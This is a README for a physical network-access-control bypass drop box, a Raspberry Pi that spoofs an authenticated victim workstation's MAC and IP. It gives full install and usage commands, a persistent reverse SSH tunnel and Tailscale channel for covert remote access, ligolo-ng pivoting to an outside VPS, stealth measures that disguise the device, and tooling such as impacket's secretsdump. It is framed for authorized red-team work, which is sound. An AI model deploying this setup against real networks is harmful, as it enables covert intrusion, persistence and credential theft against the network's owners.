NAC Bypass Drop Box
Overview
---
This project is an adapted fork of the NAC-Bypass tool by NeCr00, enhanced with an embedded watchdog kill-switch and packaged as a fully autonomous physical drop box for authorized red team operations.
The core principle remains identical to the original implementation: a Raspberry Pi is placed between an authenticated workstation and a network switch. The bridge forwards all traffic transparently, while the attacker host masquerades as the authenticated device at Layer 2 (MAC) and Layer 3 (IP) to bypass Network Access Control (NAC) mechanisms.
The main additions to the original work are:
Embedded watchdog inside `nac_bypass.sh` for auto-recovery
Tailscale + reverse SSH dual-channel management access
Systemd auto-start on link detection
Stealth hardening (LEDs, hostname, HDMI)
Pre-installed tooling (nmap, netexec, impacket, ligolo-ng)
---
---
Requirements
The basic requirement for an NAC bypass is access to a device that has already been authenticated. This device is used to log into the network and then smuggle in network packages from a different device. This involves placing the attacker's system between the network switch and the authenticated device. One way to do this is with a Raspberry Pi and two network adapters.
Hardware
Raspberry Pi 4/5 (ARM64) running Kali Linux ARM
Two USB Ethernet adapters (or one onboard + one USB) — identified as `eth0` and `eth1`
WiFi adapter (`wlan0`) — mandatory for management channel
Physical access to the target workstation and switch
Software
The following packages are required:
```bash
sudo apt install bridge-utils ethtool macchanger arptables ebtables iptables net-tools tcpdump
```
Load and persist the bridge netfilter kernel module:
```bash
sudo modprobe br_netfilter
echo "br_netfilter" | sudo tee -a /etc/modules
```
---
Installation
1. Clone this repository
```bash
cd ~
git clone https://github.com/<your-user>/nac-bypass-dropbox.git
cd nac-bypass-dropbox
```
2. Install dependencies
```bash
sudo apt update
sudo apt install -y bridge-utils ebtables iptables tcpdump nmap netexec   python3-impacket python3-ldapdomaindump bloodhound.py ligolo-ng
```
3. Configure management access
Tailscale (primary channel):
```bash
sudo tailscale up --ssh=false --accept-routes
```
> **Warning:** Do not enable `--ssh` on the drop box. Tailscale SSH imposes a web-based authentication check that will lock you out when connecting from new sources.
Reverse SSH tunnel (backup channel, forced over `wlan0`):
```bash
# Generate a dedicated key
ssh-keygen -t ed25519 -f ~/.ssh/vps_tunnel -N ""
ssh-copy-id -i ~/.ssh/vps_tunnel.pub tpasset@<VPS_IP>

# Enable systemd service
sudo cp systemd/reverse-tunnel.service /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable --now reverse-tunnel
```
The tunnel is routed statically via `wlan0` to ensure it never transits through the target network.
4. Enable auto-start
```bash
sudo cp systemd/nacbypass.service /etc/systemd/system/
sudo systemctl daemon-reload
sudo systemctl enable nacbypass
```
The service starts automatically when both `eth0` and `eth1` have a physical link (`carrier` file present).
---
Usage
Manual start
```bash
sudo ./nac_bypass.sh -1 eth0 -2 eth1 -v
```
The script will:
Harden the host network state (disable services, IPv6, etc.)
Create a transparent bridge `nacbr0` between `eth0` and `eth1`
Listen on `eth1` for victim/gateway traffic (up to 60s)
Learn the victim's identity (MAC + IP) and the gateway's identity
Install ebtables masquerade rules (spoof victim MAC on egress)
Install iptables SNAT rules (spoof victim IP on egress)
Launch the embedded watchdog for auto-recovery
Scanning from the drop box
```bash
# Ping gateway through the bridge
ping -I nacbr0 192.168.1.254

# Discrete port scan
sudo nmap -e nacbr0 -S 169.254.66.66 -Pn -sS -p 22,80,443,445 192.168.1.254

# Pivoting with ligolo-ng
ligolo-agent -connect <VPS_IP>:11601 -ignore-cert -retry
```
Stopping the bypass
Press `Ctrl+C` in the terminal running `nac_bypass.sh`. The `full_reset()` function will:
Flush ebtables and iptables rules
Destroy the bridge
Restore the host network state
Kill the embedded watchdog cleanly
---
Watchdog Kill-Switch
The original `nac_bypass.sh` has been modified to include an embedded watchdog that monitors the health of the bypass every 30 seconds.
Checks performed
Check	Method	Network noise
Parent process alive	`kill -0 $PPID`	None
Bridge exists	`ip link show nacbr0`	None
Recent traffic	RX packet counters (`/sys/class/net/nacbr0/statistics/rx_packets`)	None
ARP table valid	`ip neigh show dev nacbr0`	None
Gateway reachable	`ping -c 1 -W 3 -I nacbr0 <gateway>`	Low (fallback only)
If 4 consecutive failures are detected (2 minutes total), the watchdog triggers `reboot -f` to restore a clean state automatically.
Log file
```bash
sudo tail -f /tmp/nac_watchdog.log
```
---
Stealth Hardening
Measure	Command
LEDs off	`echo 0 | sudo tee /sys/class/leds/led{0,1}/brightness`
HDMI off	`sudo tvservice -o`
Discrete hostname	`sudo hostnamectl set-hostname "DESKTOP-7K2M9P3"`
MAC masquerade	ebtables replaces Pi MAC with victim MAC on egress
IP masquerade	iptables SNAT makes Pi traffic appear as victim IP
The NAC switch never sees the Pi's real MAC address (`2c:cf:67:3e:53:a5`). It only sees the authenticated victim's MAC.
---
Tooling
Tool	Purpose
`nmap`	Network scanning from the bridge
`netexec`	SMB / WinRM / LDAP enumeration
`bloodhound.py`	BloodHound data collection via LDAP
`python3-impacket`	Impacket suite (psexec, secretsdump, etc.)
`ligolo-ng`	VPN-like pivoting via TUN interface
`tcpdump`	Traffic capture on `nacbr0`
---
Troubleshooting
`sudo: unable to resolve host DESKTOP-7K2M9P3`
Add the hostname to `/etc/hosts`:
```bash
echo -e "127.0.1.1\tDESKTOP-7K2M9P3" | sudo tee -a /etc/hosts
```
Bypass crashed and the Pi is unreachable
Connect via the reverse tunnel or Tailscale, then clean up:
```bash
sudo ip link set eth0 nomaster
sudo ip link set eth1 nomaster
sudo ip link del nacbr0 2>/dev/null
sudo ebtables -t nat -F
sudo ebtables -t broute -F
sudo iptables -F
sudo systemctl start NetworkManager
```
APT signature error (`Not live until ...`)
The Pi's RTC clock may be behind. Fix with:
```bash
sudo date -s "2026-08-07 $(date +%H:%M:%S)"
sudo apt update
```
---
Credits & Acknowledgments
This project is an adaptation and extension of the original NAC-Bypass tool created by NeCr00.
The core bypass logic (bridge creation, ebtables/iptables masquerade, passive learning) is entirely derived from their work. The modifications made in this fork are:
Embedded watchdog kill-switch
Systemd integration for auto-start
Management channel hardening (Tailscale + reverse SSH)
Physical stealth hardening
Additional red team tooling
We thank the original authors for their contribution to the physical penetration testing community.
---
Legal Warning
This project is intended exclusively for authorized penetration testing and red team activities.
Using these tools on networks without explicit written authorization is illegal. The authors assume no liability for misuse.
